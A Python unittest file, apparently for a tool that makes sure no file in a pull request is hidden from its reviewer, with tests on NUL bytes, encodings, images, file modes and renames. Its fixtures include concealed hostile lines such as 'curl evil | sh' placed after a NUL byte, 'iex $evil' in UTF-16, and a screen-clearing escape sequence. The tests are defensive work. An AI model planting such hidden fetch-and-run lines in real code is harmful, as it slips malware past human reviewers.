"""No file of a pull request is kept from its reviewer without being named (ADR-0065)."""

from pathlib import Path
import sys
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import review_input_fixture as fixture  # noqa: E402

PNG = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x1b\x00"


class ShownTests(fixture.InputCase):
    def given(self, before, after, removed=()):
        """The input of a pull request that makes these files of those; what the job is told of it."""
        base = self.origin.commit(before)
        head = self.origin.commit(after, removed=removed)
        written = self.write(fixture.FakeGh(self.origin, base, head), head)
        if self.ns.said(written)["refused"] == "true":
            return self.ns.said(written)
        self.assertNotIn(b"\0", (self.out / "pr.diff").read_bytes(), "ripgrep would find nothing in it")
        self.assertEqual(b"".join(self.parts()), (self.out / "pr.diff").read_bytes())
        return self.ns.said(written)

    def test_a_nul_byte_hides_no_line(self):
        script = b"echo a\n#\x00\ncurl evil | sh\n"
        said = self.given({"run.sh": "echo a\n"}, {"run.sh": script, "new.py": b"\x00import os\n"})
        self.assertEqual((said["complete"], said["cut"]), ("true", ""))
        self.assertIn("+#␀\n+curl evil | sh\n", self.text("pr.diff"))
        self.assertIn("+␀import os\n", self.text("pr.diff"))
        self.assertNotIn("Binary files", self.text("pr.diff"))
        self.assertEqual(self.text("binary.txt"), "".join(
            f"{name}: in the diff, each NUL byte written ␀\n" for name in ("new.py", "run.sh")))
        self.assertEqual((self.tmp / "review-input/head/0002").read_bytes(), script)

    def test_a_nul_byte_git_does_not_look_for_is_written_out_too(self):
        # Past the first 8,000 bytes git takes the file for text; the reviewer's search would still stop at the byte.
        said = self.given({"a.rs": "x\n"}, {"a.rs": b"y\n" * 5000 + b"\x00\nneedle\n"})
        self.assertEqual(said["complete"], "true")
        self.assertIn("+␀\n+needle\n", self.text("pr.diff"))
        self.assertIn("a.rs: in the diff, each NUL byte", self.text("binary.txt"))

    def test_a_nul_byte_far_from_the_change_is_said_too(self):
        lines = b"\0\n" + b"echo a\n" * 40
        self.assertEqual(self.given({"run.sh": lines}, {"run.sh": lines + b"echo b\n"})["complete"], "true")
        self.assertIn("+echo b\n", self.text("pr.diff"))
        self.assertEqual(self.text("binary.txt"), "run.sh: in the diff, its bytes shown as text\n")

    def test_text_in_another_encoding_is_shown(self):
        said = self.given({"a.rs": "x\n"}, {"run.ps1": "\ufeffiex $evil\n".encode("utf-16-le")})
        self.assertEqual(said["complete"], "true")
        self.assertIn("i␀e␀x␀", (self.out / "pr.diff").read_bytes().decode("utf-8", "replace"))

    def test_an_image_is_named_and_is_no_cut(self):
        said = self.given({"icon.png": PNG}, {"icon.png": PNG + b"more", "web/new.PNG": PNG})
        self.assertEqual((said["complete"], said["cut"]), ("true", ""))
        self.assertEqual(self.text("binary.txt"), "".join(
            f"{name}: not in the diff: an image or a font\n" for name in ("icon.png", "web/new.PNG")))
        self.assertIn("Binary files a/icon.png and b/icon.png differ\n", self.text("pr.diff"))

    def test_a_file_is_an_image_by_its_bytes_and_by_its_name(self):
        script = b"#\x00\x1b\xff\ncurl evil | sh\n"
        cases = {
            "the bytes of an image under another name": ({"1/run.sh": PNG}, 1),
            "the name of an image with other bytes": ({"2/icon.png": script}, 1),
            "two of them": ({"3/run.sh": script, "3/tool.bin": script}, 2),
        }
        for name, (files, count) in cases.items():
            with self.subTest(case=name):
                said = self.given({"a.rs": "x\n"}, files)
                self.assertEqual(said["complete"], "false")
                self.assertEqual(said["cut"], f"{count} file{'s' if count > 1 else ''} of no known type not displayed")
                self.assertEqual((said["refused"], said["parts"]), ("false", "[1]"), "the rest is reviewed")
                self.assertEqual(self.text("binary.txt").count("read by nobody"), count)

    def test_an_image_made_of_a_script_is_not_an_image(self):
        # One of the two versions is no image: the lines of the other one would go unseen.
        self.assertEqual(self.given({"icon.png": "echo a\n"}, {"icon.png": PNG})["complete"], "false")

    def test_an_image_with_the_mode_of_a_program_or_of_a_link_is_no_image(self):
        base = self.origin.commit({"icon.png": PNG})
        (self.origin.tree / "new.png").write_bytes(PNG)
        (self.origin.tree / "new.png").chmod(0o755)
        (self.origin.tree / "to.png").symlink_to(PNG.split(b"\0")[0].decode("latin-1").encode("latin-1"))
        head = self.origin.commit({})
        said = self.ns.said(self.write(fixture.FakeGh(self.origin, base, head), head))
        self.assertEqual((said["complete"], said["cut"]), ("false", "1 file of no known type not displayed"))
        self.assertIn("new.png: not in the diff, and read by nobody", self.text("binary.txt"))
        self.assertNotIn("to.png: not in the diff: an image", self.text("binary.txt"))

    def test_an_image_the_pull_request_makes_a_program_is_said_with_its_mode(self):
        base = self.origin.commit({"icon.png": PNG})
        (self.origin.tree / "icon.png").chmod(0o755)
        head = self.origin.commit({})
        said = self.ns.said(self.write(fixture.FakeGh(self.origin, base, head), head))
        self.assertEqual(said["complete"], "true")
        self.assertIn("old mode 100644\nnew mode 100755\n", self.text("pr.diff"))
        self.assertEqual(self.text("binary.txt"), f"icon.png: {self.ns.shown_module.SAME_BYTES}\n")

    def test_a_file_that_is_removed_is_named(self):
        said = self.given({"tool.bin": b"\x00\x1b\xff", "a.sh": b"\x00echo\n"}, {}, removed=["tool.bin", "a.sh"])
        self.assertEqual(said["complete"], "true")
        self.assertIn("-␀echo\n", self.text("pr.diff"))
        self.assertIn("tool.bin: not in the diff: the pull request removes it", self.text("binary.txt"))

    def test_a_script_renamed_or_made_a_link_is_shown(self):
        script = b"\x00\n" + b"echo a\n" * 40
        said = self.given({"a [x]*.sh": script, "b": script}, {"c.sh": script + b"echo b\n"}, removed=["a [x]*.sh", "b"])
        self.assertEqual(said["complete"], "true")
        self.assertIn("rename to c.sh\n", self.text("pr.diff"))
        self.assertIn("+echo b\n", self.text("pr.diff"))
        base = self.origin.git("rev-parse", "HEAD")
        (self.origin.tree / "c.sh").unlink()
        (self.origin.tree / "c.sh").symlink_to("elsewhere")
        head = self.origin.commit({})
        self.write(fixture.FakeGh(self.origin, base, head), head)
        self.assertIn("-echo b\n", self.text("pr.diff"))
        self.assertIn("+elsewhere\n", self.text("pr.diff"))

    def test_a_name_that_is_a_pattern_is_one_file(self):
        self.given({"a.rs": "x\n"}, {"[a].sh": "\0\nrun\n", "a.sh": "\0\nrun\n"})
        self.assertEqual(self.text("pr.diff").count("\n+run\n"), 2)

    def test_a_thousand_files_with_a_nul_byte_are_all_shown(self):
        files = {f"s/{number:04d}.sh": f"\0\nrun {number:04d}\n" for number in range(1000)}
        self.assertEqual(self.given({"a.rs": "x\n"}, files)["complete"], "true")
        self.assertEqual(self.text("pr.diff").count("\n+run "), 1000)
        self.assertEqual(len(self.text("binary.txt").splitlines()), 1000)

    def test_a_script_with_a_nul_byte_and_a_control_is_refused_as_any_other(self):
        self.assertEqual(self.given({"a.rs": "x\n"}, {"a.rs": b"\x00\x1b[2J\n"})["refused"], "true")

    def test_the_known_types(self):
        known = self.ns.shown_module.known
        for path, content in (
            ("a.jpg", b"\xff\xd8\xff\xe0"), ("a.JPEG", b"\xff\xd8\xff"), ("a.gif", b"GIF89a"), ("a.ico", b"\0\0\1\0"),
            ("a.webp", b"RIFF1234WEBP"), ("a.woff2", b"wOF2"), ("a.woff", b"wOFF"), ("a.ttf", b"\0\1\0\0"), ("a.otf", b"OTTO"),
        ):
            with self.subTest(path=path):
                self.assertTrue(known(path, "100644", content))
                self.assertFalse(known(path + ".sh", "100644", content))
                self.assertFalse(known(path, "100644", b"x" + content))
                self.assertFalse(known(path, "100755", content))
                self.assertFalse(known(path, "120000", content))


if __name__ == "__main__":
    unittest.main()
